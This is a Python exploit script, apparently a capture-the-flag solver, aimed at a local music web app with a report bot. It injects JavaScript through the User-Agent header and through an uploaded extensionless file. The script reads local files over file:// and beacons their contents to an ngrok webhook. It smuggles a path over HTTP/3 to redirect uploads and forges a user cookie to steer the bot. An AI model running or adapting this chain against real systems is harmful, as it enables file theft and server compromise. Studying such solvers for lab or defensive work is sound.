import time
import httpx
import asyncio
import client
import hook
import threading
import re

URL = "http://localhost:2931"
# LEAKED = "/var/www/html/"
LEAKED = "/var/www/html/LUVSICP3.txt"
WEBHOOK = "http://0.tcp.ap.ngrok.io:18156"
http3udp = "https://localhost:4433"

class BaseAPI:
    def __init__(self, url=URL) -> None:
        self.c = httpx.AsyncClient(base_url=url, timeout=50)
        
    async def get_file_name(self):
        r = await self.c.get("/")
        filename = re.findall(r'/static/audio/(.*?)"', r.text)
        return filename[-1]
        
    async def triggernginxlog(self, hook, leakedfile):
        custom_user_agent = "<html><body><h1>Executing js in file protocol</h1></body><script>(async()=>{const content=await fetch('file://" + leakedfile + "').then(e=>e.text());console.log(`ada`);navigator.sendBeacon('" + hook + "',content);})();</script></html>"
        
        header = {
            "User-Agent": custom_user_agent
        }
        return await self.c.get("/", headers=header)
        
    async def getcsrf(self):
        r = await self.c.get("/report/csrf-token")
        self.csrf = r.json()["csrfToken"]
    
    async def index(self):
        r = await self.c.get("/report/")
        return r
    async def report(self, url: str, userToken: str = None):
        data = {
            "url":url
        }
        header = {
            "Content-Type": "application/json",
            "CSRF-Token": self.csrf
        }
        if userToken is not None:
             self.c.cookies["user"] = userToken
        r = await self.c.post("/report/", json=data, headers=header) 
        return r
    
class API(BaseAPI):
    ...
    
class HTTP3():     
    def __init__(self, url):
        self.url   =    url
        
    async def trigger_banger(self):
        configuration = client.QuicConfiguration(
            is_client=True,
            alpn_protocols=client.H3_ALPN,
            congestion_control_algorithm="reno",
            max_datagram_size=1200,
        )
        configuration.load_cert_chain("cert.pem", "key.pem")
        configuration.verify_mode = client.ssl.CERT_NONE
        # http3 accept endpoint without / and flask aka wsgi proceed it with /
        client.full_path = "check-song"
        fields = {
        "title": "Nujabes",
        "artist": "Nujabes ft. Shing02",
        "duration": "4:28",
        "image_url": "https://i1.sndcdn.com/artworks-000148574927-8f6m3n-t500x500.jpg",
        }
        filename = "nujabes_test_48k_stereo.wav"
        print(f'url: {self.url}')
        await client.main(
            configuration=configuration,
            urls=[self.url],
            data=None,
            output_dir="opt",
            local_port=0,
            include="",
            zero_rtt=False,
            file=filename,
            fields=fields,
        )
        
    async def change_upload_folder_banger(self):
        configuration = client.QuicConfiguration(
            is_client=True,
            alpn_protocols=client.H3_ALPN,
            congestion_control_algorithm="reno",
            max_datagram_size=1200,
        )
        configuration.load_cert_chain("cert.pem", "key.pem")
        configuration.verify_mode = client.ssl.CERT_NONE
        # http3 convert this path into something like \x that will not get displayed. and got into flask
        client.full_path = "/con\afig_upload?upl=/var/log/samurailove/"
        await client.main(
            configuration=configuration,
            urls=[self.url],
            data=None,
            output_dir="opt",
            local_port=0,
            include="",
            zero_rtt=False,
        )
        
    async def upload_payload(self):
        configuration = client.QuicConfiguration(
            is_client=True,
            alpn_protocols=client.H3_ALPN,
            congestion_control_algorithm="reno",
            max_datagram_size=1200,
        )
        configuration.load_cert_chain("cert.pem", "key.pem")
        configuration.verify_mode = client.ssl.CERT_NONE
        # http3 accept endpoint without / and flask aka wsgi proceed it with /
        client.full_path = "check-song"
        fields = {
            "title": "Healthcheck",
            "artist": "Nujabes ft. Healthcheck",
            "duration": "4:28",
            "image_url": "https://miro.medium.com/v2/resize:fit:1100/format:webp/0*H9Bz4iFIujpBfe6d.png",
        }
        # firefox procceed file without extension or blank extension aka (.empty) IS HTML, just by supplying HTML HEADER
        # this behaviour in firefox only XD
        filename = "lfr"
        with open(filename, "r", encoding="utf-8") as f:
            r = f.read()
        # fetch('file:///var/www/html/')
        # sendBeacon('http://0.tcp.ap.ngrok.io:18156',content
        # replace the first one fetch('anyherewithLEAKEDVAR')
        # replace the second one with WEBHOOK var
        r = r.replace("LEAKEDFILE", LEAKED).replace("HOOK", WEBHOOK)

        with open(filename, "w", encoding="utf-8") as f:
            f.write(r)

        
        await client.main(
            configuration=configuration,
            urls=[self.url],
            data=None,
            output_dir="opt",
            local_port=0,
            include="",
            zero_rtt=False,
            file='lfr.',
            fields=fields,
        )
        


import os
def log_task_error(task):
    try:
        result = task.result()
        # 
        filename = "lfr"
        with open(filename, "r", encoding="utf-8") as f:
            r = f.read()
        # fetch('file:///var/www/html/')
        # sendBeacon('http://0.tcp.ap.ngrok.io:18156',content
        # replace the first one fetch('anyherewithLEAKEDVAR')
        # replace the second one with WEBHOOK var
        r = r.replace(LEAKED, "LEAKEDFILE").replace( WEBHOOK, "HOOK")

        with open(filename, "w", encoding="utf-8") as f:
            f.write(r)
    
        print("[+] Report response:", result.text)
    except Exception as e:
        print("[-] Background task error:", e)
        
        
def run_flask():
    print('[+] Hook app started')
    hook.app.run(host='0.0.0.0', port=1339, debug=False, use_reloader=False)
    
async def main():
    api = API()
    # old-version use nginx log
    # await api.triggernginxlog(WEBHOOK, LEAKED)
    # run hook app run in another thread/background
    threading.Thread(target=run_flask, daemon=True).start()
    time.sleep(2) # wait for hook app to start
    await api.index()
    await api.getcsrf()
    await api.report(f"{WEBHOOK}/html/")
    
    http3c = HTTP3(http3udp)
    await http3c.trigger_banger()
    await http3c.change_upload_folder_banger()
    await http3c.upload_payload()
    filename = await api.get_file_name()
    # if already have firefox:
    while True :
        if hook.grabbed:
            break
        if hook.user_catch:
            try:
                print(f'user catched:',hook.forged )
                # await api.triggernginxlog(WEBHOOK, LEAKED)
                # await asyncio.sleep(0.5)

                await api.index()
                await api.getcsrf()
                        
                task = asyncio.create_task(api.report(f"file:///var/log/bot/{filename}", hook.forged))
                task.add_done_callback(log_task_error)
                
                await task
                await asyncio.sleep(1)
                
            except Exception as e:
                print('[-] Error occurred, sleeping 1s then continuing:', e)
                await asyncio.sleep(1)

            
        
if __name__ == "__main__":
    asyncio.run(main())